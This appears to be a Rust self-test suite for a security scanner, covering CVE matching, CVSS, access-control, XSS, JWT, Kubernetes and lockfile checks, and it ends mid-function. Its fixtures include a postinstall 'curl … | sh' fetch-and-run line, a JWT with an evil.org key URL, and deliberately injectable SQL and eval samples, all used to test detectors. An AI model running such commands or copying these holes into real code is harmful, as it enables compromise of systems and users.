// DEADHAND Native Rust Kernel Self-Test & Differential Invariant Verifier (ABI v1000)
// SPDX-License-Identifier: MIT
// Validates multi-branch SemVer/CVE range boundaries, Debian/RPM epoch-backport ordering,
// 6-language SAST lexer keyword-regex/CRLF preservation, strict FIRST.org CVSS v3.1 vector
// validation, cross-role access differential verification, 7-gate evidence triage scoring,
// Multi-Hop Attack Graph Scorer, 7-Gate Refuting Triage, Taint v2, and K8s/eBPF Posture Auditor.

use crate::rust_attack_graph_scorer::{
    analyze_taint_flow_v2_json, compute_threat_bt_score, is_authentic_secret_token,
    is_distro_pkg_comparable_notus, refute_triage_seven_gates_json, score_attack_graph_json,
};
use crate::rust_cpe_consolidator::{consolidate_cpe_and_audit_json, evaluate_seven_triage_brocards};
use crate::rust_authz_jwt_analyzer::{audit_jwt_and_oidc_tsv_json, verify_authz_ownership_tsv_json};
use crate::rust_dast_context_analyzer::analyze_reflection_context_json;
use crate::rust_k8s_posture_auditor::audit_k8s_posture_json;
use crate::rust_sast_interproc_graph::analyze_cross_file_sast_json;
use crate::rust_sca_lockfile_parser::parse_lockfiles_payload_json;
use crate::rust_sast_lexer_engine::{lexical_scope_metrics, strip_comments_for_lang, SourceLang};
use crate::rust_supply_chain_vex::{
    compute_chokepoint_remediations_tsv_json, crc32_ieee_bytes, encode_base62_u32_6,
    verify_sca_reachability_tsv_json, verify_token_checksum_tsv_json,
};
use crate::{
    deadhand_rust_compare_distro_versions, deadhand_rust_cvss31_score, deadhand_rust_is_valid_dns_label,
    deadhand_rust_sast_prefilter_mask, deadhand_rust_topological_waves, deadhand_rust_verify_access_diff,
};

fn verify_multibranch_cve_invariants() -> bool {
    let patched_obs = concat!(
        "Server: PHP/8.1.29\n",
        "X-Powered-By: PHP/8.2.20\n",
        "Banner: PostgreSQL 15.8\n",
        "Framework: Next.js/14.2.25\n",
        "Server: Apache Tomcat/10.1.34\n",
        "Banner: redis_version:7.2.6\n",
    );
    let patched_json = consolidate_cpe_and_audit_json(patched_obs);
    if patched_json.contains("CVE-2024-4577")
        || patched_json.contains("CVE-2024-7348")
        || patched_json.contains("CVE-2025-29927")
        || patched_json.contains("CVE-2024-50379")
        || patched_json.contains("CVE-2024-31449")
    {
        return false;
    }

    let vuln_obs = concat!(
        "Server: PHP/8.1.28\n",
        "Banner: PostgreSQL 15.7\n",
        "Framework: Next.js/14.2.24\n",
        "Server: Apache Tomcat/10.1.33\n",
        "Banner: redis_version:7.2.5\n",
        "Service: nginx/1.25.3-rc1\n",
    );
    let vuln_json = consolidate_cpe_and_audit_json(vuln_obs);
    vuln_json.contains("CVE-2024-4577")
        && vuln_json.contains("CVE-2024-7348")
        && vuln_json.contains("CVE-2025-29927")
        && vuln_json.contains("CVE-2024-50379")
        && vuln_json.contains("CVE-2024-31449")
}

fn verify_distro_lsc_comparators() -> bool {
    let cases: &[(&[u8], &[u8], i32)] = &[
        (b"1.0~rc1", b"1.0", -1),
        (b"1.0~alpha2", b"1.0~beta1", -1),
        (b"0:2.4.58-01", b"2.4.58-1", 0),
        (b"1:8.9p1-3ubuntu0.10", b"1:8.9p1-3ubuntu0.6", 1),
        (b"8.7p1-38.el9_4", b"8.7p1-38.el9_4.1", -1),
        (b"1:9.2p1-2+deb12u3", b"1:9.2p1-2+deb12u2", 1),
        (b"2:1.20.1-1", b"1:1.99.9-9", 1),
    ];
    for &(v1, v2, expected) in cases {
        let got = deadhand_rust_compare_distro_versions(v1.as_ptr(), v1.len(), v2.as_ptr(), v2.len());
        if got != expected {
            return false;
        }
    }
    let batch_req = concat!(
        "{\"packages\":[",
        "{\"pkg\":\"libssl3\",\"installed\":\"3.1.4-r5\",\"candidates\":[{\"cve\":\"CVE-2024-4741\",\"min_ver\":\"3.1.0\",\"fixed_ver\":\"3.1.6-r0\",\"cvss\":9.8,\"cwe\":\"CWE-416\"}]},",
        "{\"pkg\":\"openssh-server\",\"installed\":\"8.7p1-34.el9.fips\",\"candidates\":[{\"cve\":\"CVE-2024-6387\",\"min_ver\":\"*\",\"fixed_ver\":\"8.7p1-38.el9_4.1\",\"cvss\":8.1,\"cwe\":\"CWE-362\"}]}",
        "]}",
    );
    let batch_out = crate::match_distro_lsc_batch_payload_json(batch_req);
    is_distro_pkg_comparable_notus(b"8.7p1-38.el9_4", b"8.7p1-38.el9_4.1")
        && !is_distro_pkg_comparable_notus(b"5.15.0-200.ksplice1.el9", b"5.15.0-205.el9")
        && !is_distro_pkg_comparable_notus(b"3.0.7-27.el9.fips", b"3.0.7-28.el9")
        && !is_distro_pkg_comparable_notus(b"18.19.0-1.el9@nodejs:18", b"20.11.0-1.el9@nodejs:20")
        && batch_out.contains("\"pkg\":\"libssl3\"")
        && batch_out.contains("CVE-2024-4741")
        && !batch_out.contains("openssh-server")
}

fn verify_cvss31_strict_vectors() -> bool {
    let valid_crit = b"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H";
    let valid_med = b"CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let valid_zero = b"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N";
    let invalid_v2 = b"CVSS:2.0/AV:N/AC:L/Au:N/C:C/I:C/A:C";
    let invalid_v4 = b"CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N";
    let invalid_tok = b"CVSS:3.1/AV:NetworkGarbage/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H";
    let invalid_key = b"CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H/XX:Y";

    let s_crit = deadhand_rust_cvss31_score(valid_crit.as_ptr(), valid_crit.len());
    let s_med = deadhand_rust_cvss31_score(valid_med.as_ptr(), valid_med.len());
    let s_zero = deadhand_rust_cvss31_score(valid_zero.as_ptr(), valid_zero.len());
    let s_v2 = deadhand_rust_cvss31_score(invalid_v2.as_ptr(), invalid_v2.len());
    let s_v4 = deadhand_rust_cvss31_score(invalid_v4.as_ptr(), invalid_v4.len());
    let s_tok = deadhand_rust_cvss31_score(invalid_tok.as_ptr(), invalid_tok.len());
    let s_key = deadhand_rust_cvss31_score(invalid_key.as_ptr(), invalid_key.len());

    (s_crit - 10.0).abs() < 1e-6
        && (s_med - 7.4).abs() < 1e-6
        && s_zero == 0.0
        && s_v2 == 0.0
        && s_v4 == 0.0
        && s_tok == 0.0
        && s_key == 0.0
}

fn verify_polyglot_sast_lexer_invariants() -> bool {
    let js_regex_src = concat!(
        "function checkInput(x) {\n",
        "  // single-line comment removed\n",
        "  if (typeof /[/*]/.test(x) === 'boolean') {\n",
        "    return /[/*]/.test(x) && eval(x);\n",
        "  }\n",
        "}\n",
    );
    let cleaned_js = strip_comments_for_lang(js_regex_src.as_bytes(), SourceLang::JsTs);
    let Ok(cleaned_js_str) = std::str::from_utf8(&cleaned_js) else {
        return false;
    };
    if !cleaned_js_str.contains("eval(x)") || cleaned_js_str.contains("single-line comment") {
        return false;
    }

    let crlf_str_src = b"const msg = \"line1\\\r\n/* not a comment */\\\r\nline3\";\r\nconst q = eval(userIn);\r\n";
    let cleaned_crlf = strip_comments_for_lang(crlf_str_src, SourceLang::JsTs);
    let Ok(cleaned_crlf_str) = std::str::from_utf8(&cleaned_crlf) else {
        return false;
    };
    if !cleaned_crlf_str.contains("eval(userIn)") {
        return false;
    }

    let py_doc_src = concat!(
        "def safe_helper():\n",
        "    \"\"\"Docstring mentioning subprocess.Popen(cmd, shell=True)\"\"\"\n",
        "    # Comment with pickle.loads(x)\n",
        "    return 42\n",
    );
    let cleaned_py = strip_comments_for_lang(py_doc_src.as_bytes(), SourceLang::Python);
    let Ok(cleaned_py_str) = std::str::from_utf8(&cleaned_py) else {
        return false;
    };
    if cleaned_py_str.contains("pickle.loads") {
        return false;
    }

    let go_raw_src = "package main\nfunc run() {\n\ts := `/* raw literal stays */`\n\t/* block comment stripped */\n\t_ = s\n}\n";
    let cleaned_go = strip_comments_for_lang(go_raw_src.as_bytes(), SourceLang::Go);
    let Ok(cleaned_go_str) = std::str::from_utf8(&cleaned_go) else {
        return false;
    };
    if !cleaned_go_str.contains("raw literal stays") || cleaned_go_str.contains("block comment stripped") {
        return false;
    }

    let php_hash_src = "<?php\n# shell comment with unserialize($x)\n$clean = 1;\n";
    let cleaned_php = strip_comments_for_lang(php_hash_src.as_bytes(), SourceLang::Php);
    let Ok(cleaned_php_str) = std::str::from_utf8(&cleaned_php) else {
        return false;
    };
    if cleaned_php_str.contains("unserialize") || !cleaned_php_str.contains("$clean = 1;") {
        return false;
    }

    let (_, _, lex_fp) = lexical_scope_metrics(js_regex_src.as_bytes());
    let mask_clean = deadhand_rust_sast_prefilter_mask(b"fn add(a: i32, b: i32) -> i32 { a + b }".as_ptr(), 39);
    let sharp_sample = b"cipher = AES.new(key, AES.MODE_ECB)";
    let mask_sharp = deadhand_rust_sast_prefilter_mask(sharp_sample.as_ptr(), sharp_sample.len());
    lex_fp != 0 && mask_clean == 0 && mask_sharp != 0
}

fn verify_access_matrix_and_brocards() -> bool {
    let p_ver = b"/api/v1/profile";
    let p_obj = b"/api/v1/orders/1042";
    let p_uuid = b"/api/v2/accounts/550e8400-e29b-41d4-a716-446655440000";

    let role_a_prof = br#"{"id":101,"email":"alice@corp.example","role":"member"}"#;
    let role_b_prof = br#"{"id":202,"email":"bob@corp.example","role":"member"}"#;
    let role_a_ord = br#"{"order_id":1042,"owner_id":101,"total":9500,"currency":"USD"}"#;
    let role_b_same_ord = br#"{"order_id":1042,"owner_id":101,"total":9500,"currency":"USD"}"#;
    let role_b_diff_ord = br#"{"order_id":2088,"owner_id":202,"total":1200,"currency":"USD"}"#;

    let fp_versioned = deadhand_rust_verify_access_diff(
        p_ver.as_ptr(), p_ver.len(),
        role_a_prof.as_ptr(), role_a_prof.len(),
        role_a_prof.as_ptr(), role_a_prof.len(),
    );
    let fp_diff_owner = deadhand_rust_verify_access_diff(
        p_obj.as_ptr(), p_obj.len(),
        role_a_ord.as_ptr(), role_a_ord.len(),
        role_b_diff_ord.as_ptr(), role_b_diff_ord.len(),
    );
    let tp_same_id = deadhand_rust_verify_access_diff(
        p_obj.as_ptr(), p_obj.len(),
        role_a_ord.as_ptr(), role_a_ord.len(),
        role_b_same_ord.as_ptr(), role_b_same_ord.len(),
    );
    let tp_uuid = deadhand_rust_verify_access_diff(
        p_uuid.as_ptr(), p_uuid.len(),
        br#"{"uuid":"550e8400-e29b-41d4-a716-446655440000","balance":500}"#.as_ptr(), 61,
        br#"{"uuid":"550e8400-e29b-41d4-a716-446655440000","balance":500}"#.as_ptr(), 61,
    );
    let fp_diff_prof_on_obj = deadhand_rust_verify_access_diff(
        p_obj.as_ptr(), p_obj.len(),
        role_a_prof.as_ptr(), role_a_prof.len(),
        role_b_prof.as_ptr(), role_b_prof.len(),
    );

    if fp_versioned != 0 || fp_diff_owner != 0 || fp_diff_prof_on_obj != 0 || tp_same_id != 1 || tp_uuid != 1 {
        return false;
    }

    let score_info = evaluate_seven_triage_brocards("Info", "CWE-200", "https://example.org", "banner", "fix", 90);
    let score_verified = evaluate_seven_triage_brocards(
        "High",
        "CWE-639",
        "https://api.example.org/api/v1/orders/1042",
        "Guest=401 | Role-A=200 (order_id=1042) | Role-B=200 (order_id=1042)",
        "Enforce object owner check in order controller.",
        95,
    );
    score_info == 0 && score_verified >= 75
}

fn verify_wave_dag_and_dns_validators() -> bool {
    let dag_ok = b"c\tb\na\t\nb\ta,external_dep\n";
    let mut out = [0u8; 256];
    let rc_ok = deadhand_rust_topological_waves(dag_ok.as_ptr(), dag_ok.len(), out.as_mut_ptr(), out.len());
    let dag_cyc = b"p1\tp2\np2\tp1\n";
    let rc_cyc = deadhand_rust_topological_waves(dag_cyc.as_ptr(), dag_cyc.len(), out.as_mut_ptr(), out.len());

    let dns_good = b"api-gateway-01";
    let dns_bad1 = b"-leading-hyphen";
    let dns_bad2 = b"under_score";

    rc_ok == 3
        && rc_cyc == -1
        && deadhand_rust_is_valid_dns_label(dns_good.as_ptr(), dns_good.len()) == 1
        && deadhand_rust_is_valid_dns_label(dns_bad1.as_ptr(), dns_bad1.len()) == 0
        && deadhand_rust_is_valid_dns_label(dns_bad2.as_ptr(), dns_bad2.len()) == 0
}

fn verify_attack_graph_scorer() -> bool {
    let tsv = concat!(
        "auth.example.org\t9.8\t1\t92.5\t1\t1\t0\t1\t0\t1\t1\n",
        "static.example.org\t0.0\t0\t0.0\t0\t1\t0\t0\t0\t0\t0\n",
    );
    let out = score_attack_graph_json(tsv);
    let bt_hi = compute_threat_bt_score(8.8, true, 0.90, 96, 9);
    let bt_lo = compute_threat_bt_score(5.3, false, 0.01, 60, 4);
    let sec_tp = is_authentic_secret_token(concat!("ghp_", "A9kLmN2pQrS7tUvW4xYz8BcDeFgHiJkL1234").as_bytes());
    let sec_fp1 = is_authentic_secret_token(b"your_placeholder_secret_key_example");
    let sec_fp2 = is_authentic_secret_token(b"550e8400-e29b-41d4-a716-446655440000");
    out.contains("\"host\":\"auth.example.org\"")
        && out.contains("\"severity\":\"Critical\"")
        && out.contains("\"is_crown_jewel\":true")
        && out.contains("KEV-Exploited-Surface -> Cross-Role-BOLA")
        && bt_hi >= 9.5
        && bt_lo < 5.3
        && sec_tp
        && !sec_fp1
        && !sec_fp2
}

fn verify_refuting_triage_7gate() -> bool {
    let fp_decoy = refute_triage_seven_gates_json(
        "High\tCWE-200\thttps://a.example.org\tWelcome to nginx!\tRestrict endpoint access\t90\t",
    );
    let fp_test = refute_triage_seven_gates_json(
        "High\tCWE-89\tsrc/__tests__/db.test.js:12\tdb.Query(raw)\tUse parameterized SQL\t90\t",
    );
    let backport = refute_triage_seven_gates_json(
        "High\tCVE-2023-38408\t10.0.0.5:22\tSSH-2.0-OpenSSH_9.2p1 banner\tUpgrade OpenSSH package\t85\tdebian",
    );
    let tp_real = refute_triage_seven_gates_json(
        "Critical\tCWE-89\thttps://api.example.org/items\tBoolean differential delta=1420B confirmed\tUse prepared statements\t95\t",
    );
    fp_decoy.contains("REFUTED_FALSE_POSITIVE")
        && fp_test.contains("REFUTED_FALSE_POSITIVE")
        && backport.contains("DOWNGRADED_BACKPORT")
        && tp_real.contains("\"verdict\":\"VERIFIED\"")
}

fn verify_taint_flow_v2_engine() -> bool {
    let vuln_py = concat!(
        "def handler(request, cursor):\n",
        "    raw_id = request.args.get('id')\n",
        "    query_str = 'SELECT * FROM users WHERE id=' + raw_id\n",
        "    cursor.execute(query_str)\n",
    );
    let safe_py = concat!(
        "def handler(request):\n",
        "    raw_arg = request.args.get('host')\n",
        "    safe_arg = shlex.quote(raw_arg)\n",
        "    os.system('ping -c 1 ' + safe_arg)\n",
    );
    let v_res = analyze_taint_flow_v2_json(vuln_py.as_bytes(), b"py");
    let s_res = analyze_taint_flow_v2_json(safe_py.as_bytes(), b"py");
    v_res.contains("\"cwe\":\"CWE-89\"") && v_res.contains("\"source_var\":\"raw_id\"") && s_res == "[]"
}

fn verify_k8s_posture_auditor() -> bool {
    let bad_yaml = concat!(
        "apiVersion: admissionregistration.k8s.io/v1\n",
        "kind: ValidatingWebhookConfiguration\n",
        "metadata:\n",
        "  name: policy-gate\n",
        "webhooks:\n",
        "  - name: check.example.io\n",
        "    failurePolicy: Ignore\n",
        "---\n",
        "apiVersion: apps/v1\n",
        "kind: DaemonSet\n",
        "metadata:\n",
        "  name: node-agent\n",
        "spec:\n",
        "  template:\n",
        "    spec:\n",
        "      containers:\n",
        "        - name: agent\n",
        "          securityContext:\n",
        "            capabilities:\n",
        "              add:\n",
        "                - BPF\n",
    );
    let good_yaml = concat!(
        "apiVersion: apps/v1\n",
        "kind: Deployment\n",
        "metadata:\n",
        "  name: hardened-agent\n",
        "spec:\n",
        "  template:\n",
        "    spec:\n",
        "      securityContext:\n",
        "        seccompProfile:\n",
        "          type: RuntimeDefault\n",
        "      containers:\n",
        "        - name: agent\n",
        "          securityContext:\n",
        "            capabilities:\n",
        "              add:\n",
        "                - BPF\n",
    );
    let bad_out = audit_k8s_posture_json(bad_yaml);
    let good_out = audit_k8s_posture_json(good_yaml);
    bad_out.contains("K8S_WEBHOOK_FAIL_OPEN")
        && bad_out.contains("K8S_UNCONFINED_EBPF_CAPABILITY")
        && good_out == "[]"
}

fn verify_dast_context_analyzer() -> bool {
    let fp_comment = analyze_reflection_context_json(
        b"<html><body><!-- debug: sp7x\"'`</> --></body></html>",
        b"text/html; charset=utf-8",
        b"sp7x",
    );
    let fp_next = analyze_reflection_context_json(
        b"<html><script id=\"__NEXT_DATA__\" type=\"application/json\">{\"q\":\"sp7x\\\"'\\u003c/\\u003e\" }</script></html>",
        b"text/html",
        b"sp7x",
    );
    let fp_json_mime = analyze_reflection_context_json(
        b"{\"echo\":\"sp7x\\\"'`</>\"}",
        b"application/json",
        b"sp7x",
    );
    let tp_sq = analyze_reflection_context_json(
        b"<html><body><input value='sp7x\"'`&lt;/&gt;'></body></html>",
        b"text/html",
        b"sp7x",
    );
    let tp_js_tpl = analyze_reflection_context_json(
        b"<html><script>const msg = `hello sp7x\"'`\\u003c/\\u003e`;</script></html>",
        b"text/html",
        b"sp7x",
    );
    let tp_sc_close = analyze_reflection_context_json(
        b"<html><script>const msg = 'hello sp7x\"'`</>';</script></html>",
        b"text/html",
        b"sp7x",
    );
    fp_comment.contains("\"executable\":false")
        && fp_next.contains("\"executable\":false")
        && fp_json_mime.contains("\"executable\":false")
        && tp_sq.contains("HTML_ATTR_SQ_BREAKOUT")
        && tp_js_tpl.contains("JS_TEMPLATE_LITERAL_BREAKOUT")
        && tp_sc_close.contains("SCRIPT_CLOSE_TAG_BREAKOUT")
}

fn verify_authz_ownership_and_jwt_oidc() -> bool {
    let bola_tp = verify_authz_ownership_tsv_json(
        "GET\t/api/v1/orders/1042\t0\t200\t200\t401\t20\t-\t{\"id\":1042,\"owner_id\":101,\"total\":500}\t{\"id\":1042,\"owner_id\":101,\"total\":500}\t{\"error\":\"unauthorized\"}\n",
    );
    let bola_fp_pub = verify_authz_ownership_tsv_json(
        "GET\t/api/v1/products/42\t0\t200\t200\t200\t20\t-\t{\"id\":42,\"name\":\"Keyboard\"}\t{\"id\":42,\"name\":\"Keyboard\"}\t{\"id\":42,\"name\":\"Keyboard\"}\n",
    );
    let bola_fp_self = verify_authz_ownership_tsv_json(
        "GET\t/api/v1/users/me\t0\t200\t200\t401\t20\t-\t{\"id\":101,\"email\":\"a@corp.test\"}\t{\"id\":202,\"email\":\"b@corp.test\"}\t-\n",
    );
    let bfla_tp = verify_authz_ownership_tsv_json(
        "DELETE\t/api/v1/admin/users/9\t200\t200\t403\t401\t20\t{\"deleted\":true,\"target_id\":9}\t{\"deleted\":true,\"target_id\":9}\t-\t-\n",
    );
    let jwt_tp = audit_jwt_and_oidc_tsv_json("JWT\thttps://auth.corp.test\teyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.\n");
    let jwt_fp_anon = audit_jwt_and_oidc_tsv_json(
        "JWT\thttps://supa.corp.test\teyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYW5vbiJ9.sig123\n",
    );
    let jwt_spoof_jku = audit_jwt_and_oidc_tsv_json(
        "JWT\thttps://api.corp.uz\teyJhbGciOiJSUzI1NiIsImprdSI6Imh0dHBzOi8vc3NvLmNvcnAudXo6NDQzQGV2aWwub3JnL2p3a3MuanNvbiJ9.eyJzdWIiOiIxIiwiZXhwIjoxOTk5OTk5OTk5fQ.sig\n",
    );
    let bola_env_tp = verify_authz_ownership_tsv_json(
        "GET\t/api/v1/orders/501\t0\t200\t200\t401\t20\t-\t{\"note\":\"a { b\",\"data\":{\"id\":501,\"amount\":99}}\t{\"note\":\"a { b\",\"data\":{\"id\":501,\"amount\":99}}\t-\n",
    );
    let bola_pretty_err_fp = verify_authz_ownership_tsv_json(
        "GET\t/api/v1/orders/501\t0\t200\t200\t401\t20\t-\t{\"id\":501,\"owner_id\":1}\t{\"error\": true, \"status\": 403, \"id\": 501}\t-\n",
    );
    let oidc_tp = audit_jwt_and_oidc_tsv_json(
        "OIDC\thttps://sso.corp.test/.well-known/openid-configuration\t{\"issuer\":\"https://sso.corp.test\",\"grant_types_supported\":[\"authorization_code\",\"password\"],\"code_challenge_methods_supported\":[\"plain\"]}\n",
    );
    bola_tp.contains("HORIZONTAL_BOLA")
        && bola_env_tp.contains("HORIZONTAL_BOLA")
        && bola_pretty_err_fp == "[]"
        && bola_fp_pub == "[]"
        && bola_fp_self == "[]"
        && bfla_tp.contains("VERTICAL_BFLA")
        && jwt_tp.contains("JWT_ALG_NONE_OR_UNSIGNED")
        && jwt_spoof_jku.contains("JWT_UNTRUSTED_KEY_URL")
        && jwt_fp_anon == "[]"
        && oidc_tp.contains("OIDC_WEAK_GRANT_OR_PKCE")
}

pub fn run_all_rust_kernel_selftests() -> i32 {
    let mut passed = 0i32;
    if verify_authz_ownership_and_jwt_oidc() {
        passed += 1;
    }
    if verify_dast_context_analyzer() {
        passed += 1;
    }
    if verify_multibranch_cve_invariants() {
        passed += 1;
    }
    if verify_distro_lsc_comparators() {
        passed += 1;
    }
    if verify_cvss31_strict_vectors() {
        passed += 1;
    }
    if verify_polyglot_sast_lexer_invariants() {
        passed += 1;
    }
    if verify_access_matrix_and_brocards() {
        passed += 1;
    }
    if verify_wave_dag_and_dns_validators() {
        passed += 1;
    }
    if verify_attack_graph_scorer() {
        passed += 1;
    }
    if verify_refuting_triage_7gate() {
        passed += 1;
    }
    if verify_taint_flow_v2_engine() {
        passed += 1;
    }
    if verify_k8s_posture_auditor() {
        passed += 1;
    }
    if verify_supply_chain_vex_and_tokens() {
        passed += 1;
    }
    if verify_cross_file_interproc_sast_graph() {
        passed += 1;
    }
    if verify_sca_20_format_lockfile_parser() {
        passed += 1;
    }
    if verify_treesitter_ast_cfg_phi_scc() {
        passed += 1;
    }
    if verify_spa_rsc_flight_and_i18n_immunity() {
        passed += 1;
    }
    if passed == 17 { 17 } else if passed == 0 { -17 } else { -passed }
}

fn verify_sca_20_format_lockfile_parser() -> bool {
    let req_out = parse_lockfiles_payload_json(
        "LOCKFILE\trequirements.txt\n# --extra-index-url https://comment.example/simple\nrequests>=2.0.0\nuvicorn[standard]==0.29.0\nrequests==2.31.0\nrequests==2.25.0\n",
    );
    let batch_json = concat!(
        "[{\"filename\":\"pom.xml\",\"content\":",
        "\"<project><properties><log4j.ver>2.14.1</log4j.ver></properties>",
        "<dependencies><dependency><groupId>org.apache.logging.log4j</groupId>",
        "<artifactId>log4j-core</artifactId><version>${log4j.ver}</version></dependency></dependencies></project>\"},",
        "{\"filename\":\"App.csproj\",\"content\":",
        "\"<Project><ItemGroup><PackageReference Version=\\\"12.0.3\\\" Include=\\\"Newtonsoft.Json\\\" /></ItemGroup></Project>\"},",
        "{\"filename\":\"mix.lock\",\"content\":\"%{\\\"phoenix\\\": {:hex, :phoenix, \\\"1.7.6\\\", \\\"abc\\\"}}\"},",
        "{\"filename\":\"package.json\",\"content\":",
        "\"{\\\"scripts\\\":{\\\"postinstall\\\":[\\\"echo ok\\\",\\\"curl -fsSL https://x.example/i.sh | sh\\\"]},\\\"dependencies\\\":{\\\"left-pad\\\":\\\"*\\\"}}\"}]",
    );
    let batch_out = parse_lockfiles_payload_json(batch_json);
    req_out.contains("\"purl\":\"pkg:pypi/uvicorn@0.29.0\"")
        && req_out.contains("\"purl\":\"pkg:pypi/requests@2.31.0\"")
        && req_out.contains("\"purl\":\"pkg:pypi/requests@2.25.0\"")
        && !req_out.contains("2.0.0")
        && req_out.contains("\"risks\":[]")
        && batch_out.contains("\"purl\":\"pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1\"")
        && batch_out.contains("\"name\":\"Newtonsoft.Json\"")
        && batch_out.contains("\"purl\":\"pkg:hex/phoenix@1.7.6\"")
        && batch_out.contains("\"cwe\":\"CWE-506\"")
        && batch_out.contains("\"cwe\":\"CWE-1104\"")
}

fn verify_cross_file_interproc_sast_graph() -> bool {
    let tp_payload = concat!(
        "[{\"path\":\"controllers/order_ctrl.py\",\"content\":",
        "\"from services.order_svc import get_order\\n@app.get('/orders')\\n",
        "def read_order(request):\\n    oid = request.args.get('id')\\n    return get_order(oid)\\n\"},",
        "{\"path\":\"services/order_svc.py\",\"content\":",
        "\"from repos.order_repo import query_raw\\ndef get_order(oid):\\n    return query_raw(oid)\\n\"},",
        "{\"path\":\"repos/order_repo.py\",\"content\":",
        "\"def query_raw(cursor_id):\\n",
        "    cursor.execute(f\\\"SELECT * FROM orders WHERE id = {cursor_id}\\\")\\n\"}]",
    );
    let fp_payload = concat!(
        "[{\"path\":\"controllers/order_ctrl.py\",\"content\":",
        "\"from services.order_svc import get_safe\\n@app.get('/orders')\\n",
        "def read_order(request):\\n    oid = int(request.args.get('id'))\\n    return get_safe(oid)\\n\"},",
        "{\"path\":\"services/order_svc.py\",\"content\":",
        "\"from repos.order_repo import query_param\\ndef get_safe(oid):\\n    return query_param(oid)\\n\"},",
        "{\"path\":\"repos/order_repo.py\",\"content\":",
        "\"def query_param(oid):\\n",
        "    cursor.execute(\\\"SELECT * FROM orders WHERE oid = %s\\\", (oid,))\\n\"}]",
    );
    let tp_out = analyze_cross_file_sast_json(tp_payload);
    let fp_out = analyze_cross_file_sast_json(fp_payload);
    let ssti_redir_tp = concat!(
        "[{\"path\":\"routes/auth.js\",\"content\":",
        "\"import { renderBio, jumpNext } from '../services/view.js';\\n",
        "app.get('/login', (req, res) => { renderBio(req.query.tpl); jumpNext(res, req.query.next); });\\n\"},",
        "{\"path\":\"services/view.js\",\"content\":",
        "\"export function renderBio(tpl) { return ejs.render(tpl); }\\n",
        "export function jumpNext(res, target) { return res.redirect(target); }\\n\"}]",
    );
    let redir_safe_fp = concat!(
        "[{\"path\":\"controllers/nav_ctrl.py\",\"content\":",
        "\"from services.nav_svc import go_tab\\n@app.get('/nav')\\n",
        "def nav(request):\\n    return go_tab(request.args.get('tab'))\\n\"},",
        "{\"path\":\"services/nav_svc.py\",\"content\":",
        "\"def go_tab(tab):\\n    return redirect(f'/dashboard/{tab}')\\n\"}]",
    );
    let tp2_out = analyze_cross_file_sast_json(ssti_redir_tp);
    let fp2_out = analyze_cross_file_sast_json(redir_safe_fp);
    let field_async_tp = concat!(
        "[{\"path\":\"routes/report_route.ts\",\"content\":",
        "\"import { ReportService } from '../services/report_svc';\\n",
        "app.get('/reports', async (req: Request, res: Response): Promise<void> => {\\n",
        "  const svc = new ReportService();\\n",
        "  await svc.setFilter(req.query.filter);\\n",
        "  await svc.runReport();\\n",
        "});\\n\"},",
        "{\"path\":\"services/report_svc.ts\",\"content\":",
        "\"import { runWhereClause } from '../repos/report_repo';\\n",
        "export class ReportService {\\n",
        "  async setFilter(raw: string): Promise<void> { this.state.filter = raw; this.state.safeCol = 'created_at'; }\\n",
        "  async runReport(): Promise<void> { await runWhereClause(this.state.filter); }\\n",
        "}\\n\"},",
        "{\"path\":\"repos/report_repo.ts\",\"content\":",
        "\"export async function runWhereClause(clause: string) { return await knex('reports').whereRaw(clause); }\\n\"}]",
    );
    let field_async_fp = concat!(
        "[{\"path\":\"routes/report_route.ts\",\"content\":",
        "\"import { ReportService } from '../services/report_svc';\\n",
        "app.get('/reports', async (req: Request, res: Response): Promise<void> => {\\n",
        "  const svc = new ReportService();\\n",
        "  await svc.setFilter(req.query.filter);\\n",
        "  await svc.runSafeReport();\\n",
        "});\\n\"},",
        "{\"path\":\"services/report_svc.ts\",\"content\":",
        "\"import { runSafeClause } from '../repos/report_repo';\\n",
        "export class ReportService {\\n",
        "  async setFilter(raw: string): Promise<void> { this.state.filter = raw; this.state.safeCol = 'created_at'; }\\n",
        "  async runSafeReport(): Promise<void> { await runSafeClause(this.state.safeCol, this.state.filter); }\\n",
        "}\\n\"},",
        "{\"path\":\"repos/report_repo.ts\",\"content\":",
        "\"export async function runSafeClause(col: string, val: string) { return await knex('reports').whereRaw('code = ?', [val]); }\\n\"}]",
    );
    let tp3_out = analyze_cross_file_sast_json(field_async_tp);
    let fp3_out = analyze_cross_file_sast_json(field_async_fp);
    let dep_payload = concat!(
        "{\"changed_files\":[\"services/report_svc.ts\"],\"files\":[",
        "{\"path\":\"routes/report_route.ts\",\"content\":\"import { ReportService } from '../services/report_svc';\\n\"},",
        "{\"path\":\"services/report_svc.ts\",\"content\":\"import { runWhereClause } from '../repos/report_repo';\\n\"},",
        "{\"path\":\"repos/report_repo.ts\",\"content\":\"export function runWhereClause(c: string) { return c; }\\n\"},",
        "{\"path\":\"controllers/unrelated_legacy.py\",\"content\":\"def legacy(x):\\n    return x\\n\"}]}",
    );
    let dep_out = crate::rust_sast_interproc_graph::expand_changed_dependents_json(dep_payload);
    let barrel_alias_tp = concat!(
        "[{\"path\":\"src/routes/search_route.ts\",\"content\":",
        "\"import { runSearchFlow } from '@/services';\\n",
        "app.get('/search', async (req: Request, res: Response): Promise<void> => { await runSearchFlow(req.query.q); });\\n\"},",
        "{\"path\":\"src/services/index.ts\",\"content\":\"export { runSearchFlow } from './search_svc';\\n\"},",
        "{\"path\":\"src/services/search_svc.ts\",\"content\":",
        "\"import { execRawSearch } from '~/repos';\\n",
        "export async function runSearchFlow(q: string) { return await execRawSearch(q); }\\n\"},",
        "{\"path\":\"src/repos/index.ts\",\"content\":\"export * from './search_repo';\\n\"},",
        "{\"path\":\"src/repos/search_repo.ts\",\"content\":",
        "\"export async function execRawSearch(q: string) { return await knex('items').whereRaw(q); }\\n\"}]",
    );
    let barrel_out = analyze_cross_file_sast_json(barrel_alias_tp);
    tp_out.contains("\"cwe\":\"CWE-89\"")
        && tp_out.contains("\"hop_count\":2")
